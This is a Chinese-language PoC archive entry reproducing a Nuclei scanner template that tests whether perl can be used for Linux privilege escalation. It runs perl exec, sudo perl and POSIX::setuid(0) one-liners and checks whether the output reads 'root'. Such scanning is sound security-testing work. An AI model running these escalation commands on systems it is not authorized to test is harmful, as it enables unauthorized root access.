---
title: 'privesc-perl: Perl - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: perl
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-perl.yaml
biupoc_url: https://poc.biu.life/ti/MyGUR0Tdk-t6Fb1VGChXjxZJZWnLEjqeUZvTKPCzs4FlFRzwYK_wFUhCNGjRf9ng5uYdGO18gUUt_LcUAuA
references:
- https://www.hackingarticles.in/linux-for-pentester-perl-privilege-escalation/
- https://vk9-sec.com/perl-privilege-escalation/
- https://medium.com/@DGclasher/privilege-escalation-through-perl-environment-variables-349b39ca01
- https://red.infiltr8.io/redteam/privilege-escalation/linux/script-exploits/perl
- https://juggernaut-sec.com/capabilities/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-perl.yaml
- https://www.exploit-db.com/exploits/792
- https://opennet.ru/base/usersoft/1135791505_1370.txt.html
- https://www.rapid7.com/db/modules/exploit/unix/local/exim_perl_startup/
- https://github.com/CarterPerez-dev/Cybersecurity-Projects/blob/main/SYNOPSES/intermediate/Privesc.Playground.md
---

# privesc-perl: Perl - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MyGUR0Tdk-t6Fb1VGChXjxZJZWnLEjqeUZvTKPCzs4FlFRzwYK_wFUhCNGjRf9ng5uYdGO18gUUt_LcUAuA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：perl
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Perl is a high-level, general-purpose programming language known for its powerful text processing capabilities. It is often used for system administration, web development, and network programming. Perl's syntax and features make it well-suited for tasks such as parsing and manipulating text, making it a popular choice for various scripting and automation tasks.

## PoC

```yaml
id: privesc-perl

info:
  name: Perl - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Perl is a high-level, general-purpose programming language known for its powerful text processing capabilities. It is often used for system administration, web development, and network programming. Perl's syntax and features make it well-suited for tasks such as parsing and manipulating text, making it a popular choice for various scripting and automation tasks.
  reference:
    - https://gtfobins.github.io/gtfobins/perl/
  metadata:
    verified: true
    max-request: 4
  tags: code,linux,perl,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      perl -e 'exec "whoami";'

  - engine:
      - sh
      - bash
    source: |
      sudo perl -e 'exec "whoami";'

  - engine:
      - sh
      - bash
    source: |
      perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "whoami";'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
          - 'contains(code_4_response, "root")'
        condition: or
# digest: 4a0a00473045022024a9a58b297aaab3fe3fa859fc3460822975c172e8ef3c94ed73254ccf5cc2c202210081d1198ace6df419451923f3307228fac89dafb9c29d251234597a53ed4d4202:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-perl-perl-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-perl-perl-privilege-escalation.yaml)


## 参考链接

- https://www.hackingarticles.in/linux-for-pentester-perl-privilege-escalation/
- https://vk9-sec.com/perl-privilege-escalation/
- https://medium.com/@DGclasher/privilege-escalation-through-perl-environment-variables-349b39ca01
- https://red.infiltr8.io/redteam/privilege-escalation/linux/script-exploits/perl
- https://juggernaut-sec.com/capabilities/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-perl.yaml
- https://www.exploit-db.com/exploits/792
- https://opennet.ru/base/usersoft/1135791505_1370.txt.html
- https://www.rapid7.com/db/modules/exploit/unix/local/exim_perl_startup/
- https://github.com/CarterPerez-dev/Cybersecurity-Projects/blob/main/SYNOPSES/intermediate/Privesc.Playground.md
